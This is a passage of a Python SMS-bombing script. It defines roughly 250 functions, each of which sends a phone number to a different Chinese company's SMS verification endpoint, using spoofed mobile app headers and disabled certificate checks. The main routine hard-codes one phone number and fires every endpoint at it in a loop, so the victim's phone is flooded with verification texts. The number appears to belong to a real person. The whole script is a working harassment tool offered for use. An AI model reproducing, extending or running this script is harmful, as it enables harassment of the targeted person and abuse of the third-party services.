    headers = {'Authorization': '', 'R-Authorization': '', 'Accept': '*/*', 'client': 'Android', 'client-id': '4', 'version': '1.2.6', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'hz.baoqi56.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'HWWAFSESID=73819739b5379f1ace; HWWAFSESTIME=1790239121327'}
    payload = {'phone': phone, 'templateKey': 'shipper_user_login'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_223_manager_kanghehealth(phone):
    url = 'https://manager.kanghehealth.com/ncdpSystemService/v1/staff/sendSmsVerifyCode'
    headers = {'sign': 'd973ddd9a96c7e55380ebdf7adf8ffdc', 'timestamp': '1790239801821', 'version': '2.9.7.251', 'platform': 'android', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'manager.kanghehealth.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    payload = {'phone': phone, 'type': '11'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_224_gpjwgl(phone):
    url = 'http://www.gpjwgl.cn/appapi/common/sendSmsCode'
    headers = {'user-agent': 'Dart/3.0 (dart:io)', 'accept-encoding': 'gzip', 'host': 'www.gpjwgl.cn'}
    files = {'userId': (None, ''), 'userType': (None, ''), 'mobile': (None, phone), 'type': (None, '022001'), 'timestamp': (None, '1790328245162'), 'sign': (None, '4E61561BDB6F32E1C271E24ADC975DC4')}
    try:
        return requests.post(url, files=files, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_225_wantiku(phone):
    url = f'https://api.wantiku.com/api/Mobile/GetPasswordVerCode?Mobile={phone}'
    headers = {'Token': '', 'UserAgent': 'android/5.9.0.0-release', 'SubjectParentId': '0', 'SubjectMergerId': '535', 'SubjectLevel': '0', 'VersionNumber': '5900', 'UserId': '-1', 'SubjectId': '0', 'FakesubjectParentId': '-1', 'DeviceNumberHeader': 'a76cd32b-1d06-3ed4-a02b-60d7328fd707', 'TiKuType': '0', 'WNKSubjectParentId': '0', 'AppPackageId': '1', 'OAID': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'Hqappid': 'tk_wangongcheng', 'Hqqudao': 'VIVO', 'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'Host': 'api.wantiku.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_226_jinbuhuan(phone):
    url = 'https://jinbuhuan.net/sms/sendSms?local=zh'
    headers = {'user-agent': 'Dart/3.11 (dart:io)', 'accept': 'application/json,*/*', 'devicetype': 'android', 'accept-encoding': 'gzip', 'host': 'jinbuhuan.net', 'content-type': 'application/json; charset=utf-8', 'talk-device-id': '4f2389708818dd9c'}
    payload = {'phoneCode': '86', 'phone': phone, 'type': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_227_star_spirit(phone):
    url = 'https://api.star-spirit.com/uac/auth/v1/common/user/phone/code/get'
    headers = {'user-agent': 'zhkj-robot/1.0.0', 'accept-encoding': 'gzip', 'x-environment': 'development', 'content-type': 'application/json', 'x-client-id': '', 'x-request-id': '1ccc8170f999470b', 'accept': 'application/json', 'host': 'api.star-spirit.com', 'x-timestamp': '1790566702815', 'x-device-type': 'Mobile', 'x-app-version': '2.1.3', 'x-request-source': 'appstore', 'x-platform': 'Android'}
    params = {'phone': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_228_nest_zgznhh(phone):
    url = 'https://nest.zgznhh.com/app/auth/sms/send'
    headers = {'platform': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'nest.zgznhh.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phoneNumber': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_229_fanbuyisou(phone):
    url = 'http://app.fanbuyisou.com/api/common/sendSmsCode'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'Host': 'app.fanbuyisou.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'type': '1', 'data': 'null', 'terminal': '1'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_230_port_qiancanghui(phone):
    url = 'https://port.qiancanghui.com/app/member/public/sendCode'
    headers = {'user-agent': 'Dart/3.7 (dart:io)', 'accept-encoding': 'gzip', 'host': 'port.qiancanghui.com'}
    files = {'phoneNumber': (None, phone), 'type': (None, '1')}
    try:
        return requests.post(url, files=files, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_231_pro_jxdjjtwx(phone):
    url = 'https://pro.jxdjjtwx.com/captcha/sendSms'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'pro.jxdjjtwx.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'telephone': phone, 'appName': '用户端', 'smsEnum': 'SMS_USER_LOGIN'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_232_51bole(phone):
    url = 'https://51bole.net/v1/Sms'
    headers = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': '51bole.net', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'PHPSESSID=i3h2htbf7g482458vgi15edgj5'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_233_qiyuetea(phone):
    url = 'http://www.qiyuetea.com:8900/qy/boss/login/captcha'
    headers = {'Content-Type': 'application/json; charset=utf-8', 'Host': 'www.qiyuetea.com:8900', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    payload = {'codeType': '1', 'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_234_iotapp_ideepsmart(phone):
    url = 'https://iotapp.ideepsmart.com:30091/mobile-server/app/user/v2/sendSmsJustForRegister'
    headers = {'sign': '1790579435924', 'nonce': 'mukwrj5d0.jozyyfonoy', 'timestamp': '1790579435924', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'iotapp.ideepsmart.com:30091', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'sso_sessionid=null'}
    payload = {'phoneNumber': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_235_changqingshu_bingdee(phone):
    url = 'https://changqingshu.bingdee.com.cn/addons/shopro/index/send'
    headers = {'Accept': 'text/json', 'platform': 'App', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'changqingshu.bingdee.com.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone, 'event': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_236_platform_hubeixinglin(phone):
    url = 'http://platform.app.hubeixinglin.com/interfaces/Auth/getCode'
    headers = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'token': '', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'platform.app.hubeixinglin.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'phone': phone, 'type': 'dynamic'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_237_51jinku(phone):
    url = 'https://api.51jinku.cn/v1/auth/send-code'
    headers = {'x-vname': '0.2.3', 'x-ak': 'vivo', 'x-vcode': '13', 'x-pt': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.51jinku.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_238_write_yanxhui(phone):
    url = 'https://write.yanxhui.cn/openApi/sms/sendLoginSms'
    headers = {'version': '1.0.1', 'platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'write.yanxhui.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'mobile': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_239_36_137(phone):
    url = f'http://36.137.89.100:7777/appApi/getSmsCode/{phone}'
    headers = {'Host': '36.137.89.100:7777', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Model': ': iPA2375', 'systemType': 'Android', 'falseDel': '1', 'userType': 'ordinary_users', 'type': 'Android', 'version': '1.1.2'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_240_gyc4api_gongyecang(phone):
    url = 'http://gyc4api.gongyecang.com.cn/auth-server/app/user/getSmsCode'
    headers = {'uid': '', 'tenantid': '', 'Content-Type': 'application/json; charset=utf-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'gyc4api.gongyecang.com.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'mobile': phone, 'type': 'register'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_241_zghnzz(phone):
    url = 'http://www.zghnzz.cn/api/common/captcha'
    headers = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'version': 'v3', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.zghnzz.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'type': 'register', 'access_token': '36e2f0f231ac9852d70d739a4de14dc2'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_242_rdm_qlbeoka(phone):
    url = 'http://rdm.qlbeoka.com:10001/auth/user/phoneCode'
    headers = {'source': '1', 'channel': 'beoka', 'versionCode': '115', 'versionName': '1.3.99', 'latitude': '0.0', 'longitude': '0.0', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'rdm.qlbeoka.com:10001', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.0.0-alpha.2'}
    payload = {'phone': phone, 'type': 2}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_243_bms_tyzsls(phone):
    url = 'https://bms.tyzsls.com/admin-api/crmplus/distribution/system/user/app/v1/sendCode'
    headers = {'Authorization': 'Bearer', 'tenant-id': '99', 'token': 'Bearer', 'Content-Type': 'application/json;charset=UTF-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'bms.tyzsls.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'phone': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_244_ride_merida_ride(phone):
    url = 'https://ride.merida-ride.com/timer/openapi/sendCode'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'appm': 'vivo--iPA2375--14', 'appv': '3', 'token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'ride.merida-ride.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone': phone, 'type': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_245_120_49(phone):
    url = 'http://120.49.64.139/prod-api/register/code'
    headers = {'authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': '120.49.64.139', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'username': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_246_paipaiwenzhen(phone):
    url = 'https://paipaiwenzhen.cn/mianjie-shop-app-api/customer/login/sendSms'
    headers = {'token': '', 'Content-Type': 'application/json;charset=UTF-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Host': 'paipaiwenzhen.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'phone': phone, 'type': '1', 'appId': ''}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_247_154_64(phone):
    url = 'http://154.64.249.44:8000/api/v1/auth/sms/send-code'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': '154.64.249.44:8000', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_248_guanxiaoai(phone):
    url = 'https://api.guanxiaoai.cn/user/sendMsg'
    headers = {'User-Agent': 'Android-XT-Water-Phone', 'timestamp': '1790593293444', 'platform': 'android', 'version': '1.5.3', 'versionNum': '10500', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.guanxiaoai.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobileNo': phone, 'msgType': '2'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_249_coopaa_dowater(phone):
    url = 'https://coopaa.dowater.com/Login/SendSMS/'
    headers = {'access-key': 'Key618816200977889966', 'Token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded;charset=utf-8', 'Host': 'coopaa.dowater.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'usermobile': phone, 'fromTag': 'android'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_250_green365_cc(phone):
    url = 'https://www.green365.cc/mp/user/vcode'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.green365.cc', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'request_id': '9177971926266396', 'token': ''}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_251_ots_gdgje(phone):
    url = 'https://ots.gdgje.com/ots-business/tool/aliSms/sendNewCode'
    headers = {'Authorization': '', 'ProgramName': 'GUANGBAOAPP', 'version': '1.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'ots.gdgje.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone, 'token': 'hbUAQsU8vplroJIpHbkq7Q=='}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

# ======================== 执行入口(原流程) ========================

ALL_ENDPOINTS = [
    ep_001_asms_m_isignet,
    ep_002_passport_fanli,
    ep_003_pub_yaofangwang,
    ep_004_weapp_91160,
    ep_005_hyqb_jinnuodai,
    ep_006_touker,
    ep_007_unifyapp_guominpension,
    ep_008_ptlogin_4399,
    ep_009_yun_api_startupfun,
    ep_010_jkb_sxjgsw,
    ep_011_jdapi_jd100,
    ep_012_9377,
    ep_013_w_chengtakj,
    ep_014_jidaiapi_tianxiangkj,
    ep_015_a_xrwangluo,
    ep_016_sdbao,
    ep_017_wechat_todesk,
    ep_018_wappass_baidu,
    ep_019_ggr_jiliguala,
    ep_020_id_kuaishou,
    ep_021_id_acfun,
    ep_022_mysmp,
    ep_023_swee9_icu,
    ep_024_ai_entity_cremomo,
    ep_025_ziyue,
    ep_026_kayouxkd,
    ep_027_hs_fpv,
    ep_028_dhhapi_gean5,
    ep_029_hmdj_genesisnode1,
    ep_030_sxqqh,
    ep_031_passport_xinpianchang,
    ep_032_zfs_601book,
    ep_033_hengxingai,
    ep_034_appapi_cqryjkxxzx,
    ep_035_fly_daoran,
    ep_036_wdjapi_qingk,
    ep_037_appapi_whhsxxgs,
    ep_038_shengyinjiazhi,
    ep_039_cloud_ace_bot,
    ep_040_xiawen_tv,
    ep_041_mec_yto,
    ep_042_xizai,
    ep_043_epiaom,
    ep_044_api_cn01_tange365,
    ep_045_bds_api_cn_baseus,
    ep_046_api_game_duodian,
    ep_047_eyasapi_job5156,
    ep_048_jzmerchant_passportweb_dao,
    ep_049_jdapi_jd121,
    ep_050_budingscan,
    ep_051_ydcsmini_yundasys,
    ep_052_service_account_qiuxiang,
    ep_053_cdrtc,
    ep_054_101_42,
    ep_055_iot_app_supor,
    ep_056_qingjava_qingchunshidai,
    ep_057_portal_fluga,
    ep_058_kaishisong,
    ep_059_sxweiyong,
    ep_060_vqiot,
    ep_061_zyj_gzjingzhen,
    ep_062_yangshif,
    ep_063_guard_duoqin,
    ep_064_3985_site,
    ep_065_api_game_zubajiezuhao,
    ep_066_community_blackview4g,
    ep_067_niuche56,
    ep_068_mallapipreview_qibingdaoji,
    ep_069_job_sdjuliangnet,
    ep_070_user_daojia,
    ep_071_prd_xlcd_guoheng,
    ep_072_iot_app_supor,
    ep_073_appapi_lvcchong,
    ep_074_cxjapp_chexiang,
    ep_075_12345_linyi,
    ep_076_customer_yueyequan,
    ep_077_xyl_xinyunla,
    ep_078_xjylbz,
    ep_079_as_hypergryph,
    ep_080_starrypro_lastsurvivor,
    ep_081_47_108,
    ep_082_n_zy,
    ep_083_wappass_baidu,
    ep_084_formal_reset,
    ep_085_chetuoche,
    ep_086_animaltranslate_91smhappy,
    ep_087_apponline_365lawhelp,
    ep_088_appapi_hooply,
    ep_089_gxlns,
    ep_090_yjq,
    ep_091_jiuchao,
    ep_092_douwu_beifan888,
    ep_093_kuaiyazhineng,
    ep_094_4s12580,
    ep_095_iot_api_loncinindustries,
    ep_096_admin_xiaohuangyachuxing,
    ep_097_gateway_xsdwc,
    ep_098_ingeniouseyes,
    ep_099_ztypappapi_taichangwang,
    ep_100_magneton,
    ep_101_engineer_fengxiu,
    ep_102_apirmbprod_rongmeibao,
    ep_103_oqishang,
    ep_104_a_wdwlb,
    ep_105_trial_pro_dsfabr,
    ep_106_lwspay_luowice,
    ep_107_qipeizhitongche,
    ep_108_iyanan_yanan,
    ep_109_gateway_mymlsoft,
    ep_110_interface_darenlaiye,
    ep_111_a_wdwlb,
    ep_112_hsfye,
    ep_113_app_api_fengchaojianzhi,
    ep_114_apigateway_taipingtongren,
    ep_115_pay_youtonwangluo,
    ep_116_union_dzafc,
    ep_117_po_api_hnjxqh,
    ep_118_cqjjb,
    ep_119_gateway_smartzone,
    ep_120_mallapp_henankejia,
    ep_121_pss_txffp,
    ep_122_apikfscetc_scjtonline,
    ep_123_qtzl_etcjz,
    ep_124_kaixin_anxinxue,
    ep_125_pss_txffp,
    ep_126_jijindou,
    ep_127_95598_csg,
    ep_128_bhci,
    ep_129_qdjk,
    ep_130_qmbabys,
    ep_131_doctorbella,
    ep_132_finance_sina,
    ep_133_v3_wufazhuce,
    ep_134_cbc_iuoooo,
    ep_135_sso_gzygxy,
    ep_136_limaocx,
    ep_137_yalanguoji,
    ep_138_app_v4_ybm100,
    ep_139_gateway_cbyyk,
    ep_140_tcapp_chuangyinzi,
    ep_141_gateway_tangke2023,
    ep_142_robopoet,
    ep_143_hxj_hhsyl,
    ep_144_mall_api_linqi0518,
    ep_145_tanwan,
    ep_146_njzmpai,
    ep_147_superlion,
    ep_148_ac18pro_icamra,
    ep_149_pfm_qlbeoka,
    ep_150_prodappv2_niujinxiaoying,
    ep_151_mplay_api_shifoukeji,
    ep_152_jy_mpsj99,
    ep_153_master_huishare,
    ep_154_z8zl2oyv_qiaowenai,
    ep_155_qijulive,
    ep_156_a_shop_astar,
    ep_157_gaolihe,
    ep_158_data_mijiaoyu,
    ep_159_fengmiantech,
    ep_160_xj_kingsmith,
    ep_161_api_app_jixiangedus,
    ep_162_jd_gongfudou,
    ep_163_api_bus_lsym,
    ep_164_taichi_chint,
    ep_165_release_bshss,
    ep_166_shldw,
    ep_167_hms_ydapi_huapudao,
    ep_168_wandao_info,
    ep_169_wx_cnctzjx,
    ep_170_eyasapi_job5156,
    ep_171_shecarefertility,
    ep_172_43_143,
    ep_173_dg_huajiaxianhua,
    ep_174_ddks_top,
    ep_175_cgzd_hejihua,
    ep_176_183_62,
    ep_177_saxdashi,
    ep_178_xinxiniupi,
    ep_179_center_bd36524,
    ep_180_chunnian,
    ep_181_taasstore_dbn,
    ep_182_fanji_nxm,
    ep_183_astrocyte_tech,
    ep_184_ykt_kelas,
    ep_185_sc959,
    ep_186_as_sdwyjob,
    ep_187_zevwozdp9i_execute_api,
    ep_188_rider_tengyueda,
    ep_189_bsitefront_nanyangfangchan,
    ep_190_qsmoto,
    ep_191_admin_lanchengservice,
    ep_192_tongguiapi_jyp,
    ep_193_api_app_jixiangedus,
    ep_194_api_applet_zhiliaobiaoxun,
    ep_195_tuini_api_ex_kuaizi,
    ep_196_nbminstar,
    ep_197_hanvon,
    ep_198_mxstc,
    ep_199_lz_lcnye,
    ep_200_prod_api_shineray_motors,
    ep_201_investingov,
    ep_202_iam_jinbizhihui,
    ep_203_47_97,
    ep_204_sso_p_asia,
    ep_205_5aww,
    ep_206_server_pharnexcloud,
    ep_207_112_124,
    ep_208_lt95,
    ep_209_panda_home,
    ep_210_xapp_ixingoo,
    ep_211_wap_dljngw,
    ep_212_tingmate,
    ep_213_douzhihui_co,
    ep_214_maogp,
    ep_215_qljkw,
    ep_216_client_ohplay,
    ep_217_lwspay_luowice,
    ep_218_yeshi_me,
    ep_219_lt95,
    ep_220_rainnest_chcmall,
    ep_221_unionhtgl_yitaopu,
    ep_222_hz_baoqi56,
    ep_223_manager_kanghehealth,
    ep_224_gpjwgl,
    ep_225_wantiku,
    ep_226_jinbuhuan,
    ep_227_star_spirit,
    ep_228_nest_zgznhh,
    ep_229_fanbuyisou,
    ep_230_port_qiancanghui,
    ep_231_pro_jxdjjtwx,
    ep_232_51bole,
    ep_233_qiyuetea,
    ep_234_iotapp_ideepsmart,
    ep_235_changqingshu_bingdee,
    ep_236_platform_hubeixinglin,
    ep_237_51jinku,
    ep_238_write_yanxhui,
    ep_239_36_137,
    ep_240_gyc4api_gongyecang,
    ep_241_zghnzz,
    ep_242_rdm_qlbeoka,
    ep_243_bms_tyzsls,
    ep_244_ride_merida_ride,
    ep_245_120_49,
    ep_246_paipaiwenzhen,
    ep_247_154_64,
    ep_248_guanxiaoai,
    ep_249_coopaa_dowater,
    ep_250_green365_cc,
    ep_251_ots_gdgje,
]


def main():
    phone = '15893905227'
    if not phone.isdigit() or len(phone) != 11:
        print('手机号格式错误')
        return
    total = len(ALL_ENDPOINTS)
    for i, fn in enumerate(ALL_ENDPOINTS, 1):
        print(f'[{i}/{total}] 发送中...', end=' ')
        try:
            fn(phone)
            print('OK')
        except Exception:
            print('FAIL')
        time.sleep(0.1)


if __name__ == '__main__':
    main()
